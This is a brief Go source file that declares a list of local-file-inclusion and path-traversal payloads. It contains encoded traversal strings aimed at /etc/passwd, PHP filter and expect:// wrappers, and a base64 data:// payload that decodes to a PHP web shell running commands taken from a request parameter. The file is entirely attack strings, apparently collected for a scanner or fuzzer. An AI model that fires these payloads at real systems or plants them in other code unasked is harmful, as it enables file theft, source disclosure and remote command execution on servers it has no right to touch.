package payloads

var X = []string{
	"../../../etc/passwd",
	"..%2F..%2Fetc%2Fpasswd",
	"..%c0%af..%c0%afetc/passwd",
	"php://filter/convert.base64-encode/resource=index.php",
	"expect://id",
	"data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+",
}
